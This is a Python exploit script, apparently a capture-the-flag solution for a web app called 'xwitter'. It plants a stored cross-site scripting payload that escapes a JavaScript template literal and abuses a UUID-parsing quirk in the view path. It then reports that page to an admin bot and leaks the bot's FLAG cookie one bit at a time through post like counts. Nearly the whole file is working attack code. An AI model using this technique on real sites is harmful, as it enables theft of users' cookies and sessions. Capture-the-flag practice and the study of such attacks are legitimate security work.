#!/usr/bin/env python3
# usage: xwitter.py WEB_BASE BOT_BASE   (e.g. http://host:3000 http://host:1337)
import sys, re, json, time, urllib.request, urllib.error, urllib.parse

WEB = sys.argv[1].rstrip("/")
BOT = sys.argv[2].rstrip("/")
L = 80  # max cookie chars after "FLAG="


class NoRedir(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None


op = urllib.request.build_opener(NoRedir)


def mk(content):
    data = urllib.parse.urlencode({"content": content}).encode()
    try:
        op.open(urllib.request.Request(WEB + "/xweet", data=data))
    except urllib.error.HTTPError as e:
        loc = e.headers["Location"]
        return loc.rsplit("/", 1)[1]
    raise SystemExit("no redirect")


OFF = int(sys.argv[3]) if len(sys.argv) > 3 else 0  # first cookie char to leak
N = L - OFF
# one slot per bit: the bot likes slot (i, b) once when bit b of char OFF+i is set
ids = [mk("slot%d" % i) for i in range(7 * N)]

code = (
    "(async function(){var I=`" + ",".join(ids) + "`.split(`,`),c=document.cookie.slice(5+" + str(OFF) + "),p=[];"
    "for(var i=0;i!=Math.min(c.length," + str(N) + ");i++){var v=c.charCodeAt(i);"
    "for(var b=0;b!=7;b++)if(Math.floor(v/2**b)%2)p.push(fetch(`/like/`+I[7*i+b],{method:`POST`}))}"
    "await Promise.all(p)})()"
)
# first backtick closes the template literal left open by the escaped closing backtick
payload = "`);}" + code + ";(function(){//"  # close click() first so CODE runs at top level
for ch in "<>&'\"\n\r":
    assert ch not in payload
pid = mk(payload)
path = "view/%7B" + pid + "%5C"   # '{' + uuid + '\' : uuid.Parse ignores 1st/last char of 38-len form

req = urllib.request.Request(BOT + "/api/report", data=json.dumps({"path": path}).encode(),
                             headers={"Content-Type": "application/json"})
print("report:", urllib.request.urlopen(req, timeout=60).read(), file=sys.stderr)
time.sleep(2)


def likes(i):
    h = urllib.request.urlopen(WEB + "/view/" + i).read().decode()
    return int(re.search(r"Likes: (\d+)", h).group(1))


out = ""
for i in range(N):
    v = sum(likes(ids[7 * i + b]) << b for b in range(7))
    if v == 0:
        break
    out += chr(v)
print("cookie value from offset %d:" % OFF, out, file=sys.stderr)
print(out)
